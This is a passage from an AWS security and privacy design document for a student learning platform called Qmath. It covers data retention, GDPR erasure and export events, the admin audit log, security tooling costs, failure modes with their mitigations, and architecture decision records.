| `qmath-admin-audit-<env>` (security account) | Admin audit records | Object Lock compliance 730 d prod, governance 1 d dev. Lifecycle to Glacier IR after 90 d |
| `qmath-org-cloudtrail-<id>` (security account) | CloudTrail | 400 d (Glacier IR after 90 d) |
| `qmath-waf-logs-prod` | WAF BLOCK and COUNT logs | 30 d |

### Retention policy per data class (PRV-04; to be confirmed by legal counsel and published in the privacy notice)
| Data class | Owner module | Raw retention | Then |
|---|---|---|---|
| Account and profile (name, email, locale) | auth/profile | Account lifetime. Inactive for 24 months → 30-day warning email → erasure flow | — |
| Learning profile (strengths, scores, attempts) | analytics/exams | Account lifetime | Erased with the account |
| Raw interaction events and device signals (consented) | analytics | **90 days** (S3 lifecycle on `raw/`) | Aggregated daily into `curated/` (pseudonymized), kept 25 months, then deleted |
| Tutor Q&A text | tutor | **12 months** (DynamoDB TTL) | Topic and difficulty aggregates only, no text |
| Exam attempts and AI feedback | exams | Account lifetime | Erased with the account |
| Planner items, iCal token | planner | Account lifetime. Completed items 12 months (TTL) | — |
| In-app notifications | notifications | 90 days (TTL) | — |
| Email send log (SES events) | notifications | 30 days | — |
| Billing records (invoice ID, amount, VAT, date) | billing | **7 years** (Bokföringslagen) | Delete |
| Card data | Stripe only | Never in Qmath (PRV-06) | — |
| Application logs (CloudWatch) | all | 30 d prod / 7 d dev | Delete |
| Bedrock model invocation logs | tutor | **Disabled** at launch. If enabled for debugging: 7 d, EU bucket, `pii` key | — |
| Admin audit log | admin | 2 years (Object Lock) | Delete |
| CloudTrail | security | 400 days | Delete |
| Backups (PITR, AWS Backup) | platform | 35 days | Natural expiry; erasure ledger replayed on restore |
| DSAR exports | privacy | 7 days | Delete |

### Events emitted (bus `qmath-domain-<env>`, `source` = `qmath.privacy` or `qmath.admin`)
| detail-type | Producer | Consumers | Detail (no direct PII) |
|---|---|---|---|
| `privacy.consent.changed` | privacy | analytics (cache invalidation), notifications (product-email opt-in) | `{sub, pid, purposes, policyVersion, ts}` |
| `privacy.export.requested` | privacy | **every module in the registry** | `{requestId, sub, pid, requestedBy}` |
| `privacy.export.module_completed` | each module | privacy tracker | `{requestId, module, objectKey, status}` |
| `privacy.export.completed` | privacy | notifications | `{requestId, sub}` |
| `privacy.erasure.requested` | privacy | **every module in the registry** | `{requestId, sub, pid, requestedBy}` |
| `privacy.erasure.module_completed` | each module | privacy tracker | `{requestId, module, status, itemsDeleted}` |
| `privacy.erasure.completed` / `privacy.erasure.failed` | privacy | admin (dashboard), notifications | `{requestId, pid}` |
| `admin.action.performed` | admin | security alert rules, ops dashboard | `{auditId, actorSub, action, targetType, targetId, result}` |

**Consumed:** `account.suspended` (auth) → privacy marks pending exports invalid. `subscription.changed` is not consumed.

**Module registry contract:** every module CDK stack must include the `PrivacyParticipant` construct. It creates the SQS queue, the EventBridge rules for `privacy.*.requested`, the handler and the SSM parameter `/qmath/privacy/participants/<module>`. A CDK Aspect fails synth if a stack that owns a DynamoDB table tagged `data-class=personal` lacks a `PrivacyParticipant`.

### Admin audit record schema (JSON Lines, one object per event)
`{auditId(ULID), ts, env, actor:{sub, groups, ip, userAgentHash, mfaMethod, authTime}, action ("account.suspend", "billing.refund", "privacy.erasure.request", "flag.update", "maintenance.set", "cms.publish", "pii.view", "audit.query"), target:{type, id(opaque)}, reason (required for sensitive actions, free text with a PII warning in the UI), requestId, phase:"intent|outcome", result, diff:{before,after} (for flags and config only; PII fields hashed), prevHash}`. Object key: `dt=YYYY-MM-DD/hour=HH/<auditId>.json`. **Reads of student PII are logged** (`pii.view`, `account.search`), as well as writes.

## 6. Cost drivers

Assumptions:
- 1k students ≈ 3M edge requests/month. 10k students ≈ 30M.
- About 25 Lambda functions in prod.
- About 250 Config-recorded resources.
- Admin actions < 20k/month.
- DSAR requests < 50/month.

| Item | 1k students (USD/mo) | 10k students (USD/mo) | Notes |
|---|---|---|---|
| WAF prod ACL (1 ACL, 6 rules) | 13 | 29 | USD 5 ACL + USD 6 rules + USD 0.60/M requests. WAF evaluates every request, including cache hits |
| WAF dev ACL | 6 | 6 | Alternative: a CloudFront Function header check at about USD 0 (lean option) |
| WAF logs (filtered) | 0.5 | 2 | BLOCK and COUNT only |
| Shield Standard | 0 | 0 | |
| Cognito admin pool Plus | 0.2 | 0.4 | USD 0.02/MAU × 10–20 admins (student pool cost belongs to the identity domain) |
| Cognito student pool WAF ACL (regional) | 0 (deferred) | 8 | Added when sign-in abuse metrics trigger |
| KMS CMKs (prod 3 + security 1; dev 3) | 8 | 10 | USD 1/key + requests. Dev could use AWS-owned keys to save USD 3 |
| Secrets Manager (7 prod, 7 dev) | 6 | 6.5 | USD 0.40/secret |
| CloudTrail org trail + data events | 1 | 2 | First copy of management events free. Data events on 2 buckets only |
| GuardDuty (prod/dev/security/mgmt) | 7 | 14 | Volume-based. S3 protection grows with origin GETs. 30-day free trial at start **(verify)** |
| Security Hub CSPM (prod + mgmt, FSBP) | 6 | 10 | ≈ USD 0.001 per check **(verify)** |
| AWS Config (prod + mgmt, periodic) | 4 | 6 | Daily recording avoids per-deploy CI churn **(verify)** |
| IAM Access Analyzer (external) | 0 | 0 | Unused-access analyzer deferred (≈ USD 0.20/role/month → about USD 12) |
| Access Analyzer unused access | 0 (deferred) | 12 | Turn on at 10k scale or run quarterly |
| Inspector Lambda standard (prod) | 6 | 8 | ≈ USD 0.30/function/month **(verify)** |
| Admin audit S3 + Athena | 0.5 | 1 | |
| Privacy SFN + Lambdas + exports | 0.5 | 2 | |
| Security alarms, SNS, Slack integration | 1 | 2 | Slack integration is free. About 10 CloudWatch alarms |
| **Total (recommended launch)** | **≈ 60** | **≈ 119** | About 20–30 % of the launch budget. Most of it is WAF and posture tooling |
| *Lean launch option* | *≈ 40* | — | Drop Inspector (CI scanning only), dev WAF → CloudFront Function, AWS-owned keys in dev, CSPM delayed to month 3 |

## 7. Failure modes & resilience

| Failure | Blast radius | Mitigation |
|---|---|---|
| WAF false positive (CMS body size, LaTeX payloads matched as XSS, Stripe webhook) | Module features or billing | 14 days in COUNT mode, scoped exclusions on `/api/cms/*` and `/api/webhooks/stripe`, alarm on block-rate jumps, runbook to switch a rule to COUNT |
| HTTP API reached directly, bypassing CloudFront and WAF | WAF controls skipped (JWT and throttling still apply) | Default endpoint disabled, origin-verify header, alarm on rejects > 50/h, regular secret rotation |
| Audit bucket write fails (cross-account, KMS, S3) | Admin actions blocked (fail closed). Students unaffected | Retries with backoff (3×). Admin UI shows "audit unavailable". Alarm. Admin actions are not time-critical, and the student plane is independent |
| Object Lock retention set wrong (too long) | Storage cannot be deleted | Test in dev with governance mode. Compliance mode is set in prod only after review. Records are small (MB/year) |
| KMS key disabled or scheduled for deletion | Every table and bucket on that key is unreadable, so the whole affected module set is down | SCP deny except break-glass, 30-day window, EventBridge alert in < 5 min, quarterly key-policy review |
| Secrets Manager or KMS regional degradation | New cold starts fail to fetch secrets | Extension cache of 300 s. Existing warm containers keep working |
| Erasure handler fails in a module | GDPR deadline at risk, other modules unaffected | Idempotent handlers, SQS DLQ per consumer, 72 h timeout alarm, admin "stuck requests" view with redrive, 30-day deadline alarm at day 20 |
| Backup restore resurrects erased users | GDPR breach | Erasure ledger replay is a **mandatory step** in the restore runbook (Lambda `privacy-ledger-replay` runs against the restored tables before traffic is switched) |
| Consent snapshot read fails | Analytics ingest only | Fail closed: drop non-essential events and keep essential ones. The learning path is unaffected (FR-ANL-01) |
| SCP blocks a needed global API (deploy break) | Deploys in that OU | Attach to the dev OU first for 2 weeks. Break-glass exemption. Policy simulator tests in CI |
| Identity Center outage | Developers locked out | Break-glass user, tested every quarter |
| Compromised admin (credential or session theft) | Admin plane | IP allowlist, passkey MFA, Plus threat protection, 15 min access tokens, step-up, two-person rule for erasure and large refunds, audit alerting. Runbook: disable the user in the admin pool, global sign-out, rotate the IP set, review the audit log |
| Leaked Stripe key | Billing | Restricted key scope, rotation runbook (< 30 min), Stripe dashboard alerts |
| Malicious or buggy CMS content (XSS) | Student or admin sessions | Sanitize on write and render, CSP plus Trusted Types, four-eyes publishing, CSP report alarms |
| Alerting channel down (Slack) | Delayed response | Email subscription in parallel. GuardDuty and Security Hub consoles are the source of truth |
| Personal data breach | Legal (GDPR Art. 33/34) | Breach runbook: contain, scope it using CloudTrail data events and the KMS decrypt trail, notify **IMY within 72 h**, notify affected users if high risk |

## 8. eu-north-1 availability notes

- **WAF for CloudFront, ACM certificates for CloudFront, and CloudFront metrics** live in **us-east-1** by design. They hold configuration only, not student data. WAF logs contain IPs, which are personal data. Send them to an S3 bucket in eu-north-1 if the CLOUDFRONT-scope log destination allows a bucket in another region **(verify)**. Otherwise use a us-east-1 Firehose delivering to an eu-north-1 bucket, which keeps only transient transit outside the EU, and document it in the ROPA.
- **CloudFront edges** process requests globally. Mitigations: `PriceClass_100` (EU and North America edges), `CachingDisabled` on all `/api/*` paths so no personal data is cached at the edge, and no Lambda@Edge. Record this in the DPIA as transient transit processing.
- **Bedrock EU cross-region inference** routes to the EU regions in the SCP allowlist. Keep that list in sync with the EU profile's published destination regions (AI domain).
- GuardDuty, Security Hub CSPM, Config, Access Analyzer, Inspector, CloudTrail, Secrets Manager, KMS, Step Functions, Athena, Glue, S3 Object Lock and Identity Center are expected to be available in eu-north-1. **Verify** GuardDuty Lambda Protection, Inspector Lambda code scanning (deferred anyway) and Cognito Plus/passkey features in eu-north-1 before you rely on them. Fallback: Inspector scanning in CI with `inspector-sbomgen` + the `ScanSbom` API from eu-central-1, which sends only SBOM metadata and no personal data.
- **Amazon Q Developer in chat applications (formerly AWS Chatbot)** is a global service. Alert payloads leave the EU, so the input transformers strip IPs and user identifiers.
- **CloudTrail Lake** (the alternative audit store) would be in eu-north-1. Verify pricing and availability if you choose it.

## 9. Diagram notes

**Containers or groups**
- `AWS Organization`, which contains these accounts:
  - `Management` (Identity Center, SCPs and RCPs, break-glass user, Budgets).
  - `Security` (log-archive buckets, delegated security services, Athena `qmath-audit`, SNS security alerts).
  - `Prod`.
  - `Dev`, drawn as a smaller mirror of Prod.
- Inside Prod: `Edge (global / us-east-1)` (CloudFront ×3, WAF ACL, Shield Std, response headers policies, ACM), `eu-north-1 regional` (API GW ×2, Cognito ×2, Lambdas, DynamoDB privacy tables, S3 export bucket, Step Functions ×2, EventBridge bus, Secrets Manager, KMS keys).
- `External`: Stripe, Google/Microsoft/Apple IdPs, Slack, GitHub Actions, IMY (regulator, off-diagram note).

**Nodes**

| Group | Nodes |
|---|---|
| Edge | `WAF qmath-edge-acl-prod`, `Shield Standard`, `CF app.qmath`, `CF admin.qmath`, `CF api.qmath`, `Response Headers Policy` |
| Identity | `Cognito qmath-students (Essentials)`, `Cognito qmath-admins (Plus, MFA required)` |
| Privacy (eu-north-1) | `Privacy API Lambda`, `SFN qmath-dsar-export`, `SFN qmath-erasure`, `DDB consent`, `DDB pseudonyms`, `DDB privacy-requests`, `DDB erasure-ledger`, `S3 privacy-exports`, `EventBridge Scheduler (erasure grace)` |
| Security account | `S3 org-cloudtrail (KMS audit)`, `S3 admin-audit (Object Lock COMPLIANCE)`, `Glue/Athena qmath-audit`, `GuardDuty (delegated admin)`, `Security Hub CSPM`, `Access Analyzer`, `EventBridge security bus`, `SNS qmath-security-alerts` |
| Prod detection | `Inspector (Lambda)`, `AWS Config`, `CloudTrail (org trail member)` |
| Keys and secrets | `KMS pii`, `KMS analytics`, `KMS secrets`, `KMS audit (security account)`, `Secrets Manager (Stripe, OAuth, origin-verify, iCal HMAC)` |
| CI | `GitHub Actions` → `OIDC role` with gate badges: gitleaks, Semgrep, osv-scanner, cdk-nag, cfn-guard, Access Analyzer validate |

**Edges** (label = protocol / auth)
1. User → CF app/admin/api (HTTPS) → WAF (inline).
2. CF api → API GW (HTTPS + X-Origin-Verify) → JWT authorizer → Cognito (JWKS).
3. Admin SPA → Cognito admins (OAuth PKCE + MFA).
4. Admin Lambda → S3 admin-audit (cross-account PutObject, dashed red "fail-closed").
5. Auditor → admin API → Athena (cross-account role) → S3 admin-audit.
6. Privacy Lambda → EventBridge `privacy.*.requested` → fan-out arrows to every module's SQS (draw one bundled arrow labelled "all modules via PrivacyParticipant") → `module_completed` back to the tracker.
7. SFN erasure → Cognito `AdminDeleteUser` (last), → erasure ledger.
8. All accounts → CloudTrail org trail → S3 security account. GuardDuty, Security Hub and Access Analyzer → EventBridge security bus → SNS → Email and Slack.
9. SCP and RCP drawn as a shield overlay on the Workloads OU with the label "EU regions only; non-EU Bedrock profiles denied".
10. Lambda → Secrets Manager (extension, cache 300 s) and Lambda → KMS (ViaService).

## 10. ADR candidates

| # | Decision | Options considered | Recommendation | Rationale |
|---|---|---|---|---|
| ADR-SEC-01 | Where logs and security tooling live | (a) management account (b) prod account (c) dedicated `security` account | **(c)** | Free. Separation of duties: prod operators cannot delete CloudTrail or audit evidence. Matches the AWS SRA, and the management account stays minimal |
| ADR-SEC-02 | WAF for the API | (a) REST API + regional WAF (b) HTTP API behind CloudFront + edge WAF + origin-verify header (c) no WAF on the API | **(b)** | HTTP API costs about 70 % less per request than REST and has no native WAF. One edge ACL covers everything. Residual bypass risk is covered by JWT and throttling |
| ADR-SEC-03 | Admin audit store | (a) S3 Object Lock + Athena (b) CloudTrail Lake custom events (c) DynamoDB with streams (d) CloudWatch Logs | **(a)** | Lowest cost, immutable (compliance mode), cross-account isolation, SQL through Athena. CloudTrail Lake is a good managed alternative if a fixed ingest cost is acceptable. (c) and (d) are mutable |
| ADR-SEC-04 | KMS key strategy | (a) AWS-owned keys everywhere (b) CMK per data class (c) CMK per module (d) per-user keys | **(b)** | USD 4–5/account gives decrypt-level separation (analysts ≠ PII) and audit evidence. (c) costs more for little gain. (d) costs USD 10k/month |
| ADR-SEC-05 | Secrets store | Secrets Manager vs SSM SecureString | **Secrets Manager for real secrets, SSM for configuration** | Rotation staging, resource policies and CloudFormation dynamic references for about USD 3/month |
| ADR-SEC-06 | Pseudonym derivation | (a) HMAC(pepper, sub) (b) random UUID + mapping table | **(b)** | A pepper leak would re-identify everything under (a). Under (b), deleting the mapping row unlinks the data at erasure. Costs one table |
| ADR-SEC-07 | Erasure orchestration | (a) synchronous calls to each module API (b) EventBridge fan-out + Step Functions tracker + module registry | **(b)** | Modules stay independent (NFR-01/02). Retries and DLQs give durability, and the registry and CDK Aspect stop new modules from being forgotten |
| ADR-SEC-08 | Erasure grace period | (a) immediate (b) 7 days, account disabled at once (c) 30 days | **(b)** (product and legal to confirm) | Protects against mistaken or hijacked deletions and stays well inside the 1-month GDPR deadline. Access stops immediately |
| ADR-SEC-09 | Posture tooling at launch | (a) none (b) CSPM + Config in prod only (c) all accounts + CIS + Inspector code scanning | **(b)** + Inspector Lambda standard | About USD 16/month. cdk-nag and cfn-guard catch issues before deploy, and CSPM catches drift in prod |
| ADR-SEC-10 | CMS widgets | (a) author-supplied JS/HTML (b) registry of bundled widgets + schema-validated params (c) sandboxed cross-origin iframes | **(b)** now, **(c)** if third-party widgets are ever needed | Removes stored-XSS risk while still meeting FR-ADM-07 |
| ADR-SEC-11 | WAF ACL topology | One ACL per distribution vs one shared ACL with host-scoped rules | **Shared** (prod), with a separate dev ACL | Saves about USD 10/month. The admin allowlist is still enforced by a host and path match. The trade-off is that one config change affects every distribution, mitigated by CDK review and COUNT-first rollout |

## 11. Interfaces with other domains / open risks

**Interfaces**
- **Networking/edge:** owns the CloudFront distributions. It must attach `qmath-edge-acl-prod` and the headers policies, disable the `execute-api` endpoint, add the origin header and use `PriceClass_100`. Decide whether the API sits on `api.qmath.<tld>` or as `/api/*` on each SPA distribution (CSP `connect-src` depends on it). Evaluate the CloudFront flat-rate plans, which bundle WAF, against the pay-as-you-go WAF cost above.
- **Identity:** Plus tier for the admin pool, refresh-token rotation, the pre-token `pid` claim, the pre-signup trigger with explicit account linking, and `AdminDisableUser`/`AdminDeleteUser` permissions for the privacy module.
- **Analytics:** curated data must be **Apache Iceberg** (Glue catalog) or another row-deletable format so that erasure can delete by `pid`. Raw lifecycle is 90 d. Analysts get decrypt on the `analytics` key only. The ingest must enforce the consent gate.
- **AI tutor:** Bedrock invocation logging off, SCP allowlist kept in sync with the EU inference profile regions, tutor Q&A TTL of 12 months, and use of `@qmath/render` for output.
- **Billing:** Stripe restricted key, hosted Checkout (SAQ-A), 7-year minimized invoice retention, Stripe customer deletion inside the erasure handler.
- **Every module:** must include the `PrivacyParticipant` construct, use the `@qmath/middleware` package (origin check, validation, redacting logger) and tag tables with `data-class`.
- **Observability:** shares the SNS and Slack channel conventions. Admin dashboard tiles for "stuck privacy requests" and "security findings by severity".
- **Data/backup:** the backup retention of 35 days defines how long an erasure takes to propagate. The restore runbook must call the ledger replay.
- **CI/CD:** gate order, cdk-nag suppressions reviewed by CODEOWNERS (security), and SCP simulation tests.

**Subprocessors / DPA (to list in the privacy notice and ROPA)**
- **AWS:** the AWS GDPR DPA is part of the Service Terms, with SCCs included. Data stays in the eu-north-1 and EU inference regions.
- **Stripe:** Stripe Payments Europe Ltd (Ireland) acts as processor for payments and as an independent controller for fraud and KYC. Accept the Stripe DPA. Transfers outside the EU rely on SCCs or the EU-US Data Privacy Framework.
- **Google, Microsoft, Apple:** independent controllers when the student chooses social sign-in.
- **Anthropic** is **not** a subprocessor when it is reached through Bedrock, because AWS is the processor. Confirm in the Bedrock data-privacy terms.
- **Slack and GitHub:** operational tools only, and must never receive student PII.

**Open risks and decisions needed**
1. Legal confirmation of the retention periods (§5) and of the 7-day erasure grace period. A **DPIA is recommended** because of behavioural profiling, AI processing and device signals (PRV-02).
2. Minors: some first-year students may be under 18. Swedish digital consent age is 13, so the risk is low, but the privacy notice should say so.
3. Art. 22: AI grading of practice exams has no legal effect. Disclose it and provide a "request human review" link.
4. Under the student pool's Essentials tier there is no adaptive authentication. Credential-stuffing defence relies on Cognito lockout and a regional WAF ACL added when triggered (≈ USD 8). Track the `SignInSuccesses` vs failure ratio.
5. The admin IP allowlist fits poorly with remote work. Options: a fixed-egress VPN or a managed IP set updated by a runbook. If it is dropped, keep passkey-only MFA plus Plus threat protection.
6. The price figures marked **(verify)** must be confirmed. The security tooling budget is about USD 60/month at launch, so the lean option may be needed if AI spend runs hot.
7. The brief mentions a USD 3,000/month figure. If that is the ceiling at scale, add Access Analyzer unused access, Inspector code scanning, GuardDuty Malware Protection for S3 (for any future student uploads) and Security Hub (unified) exposure analysis.
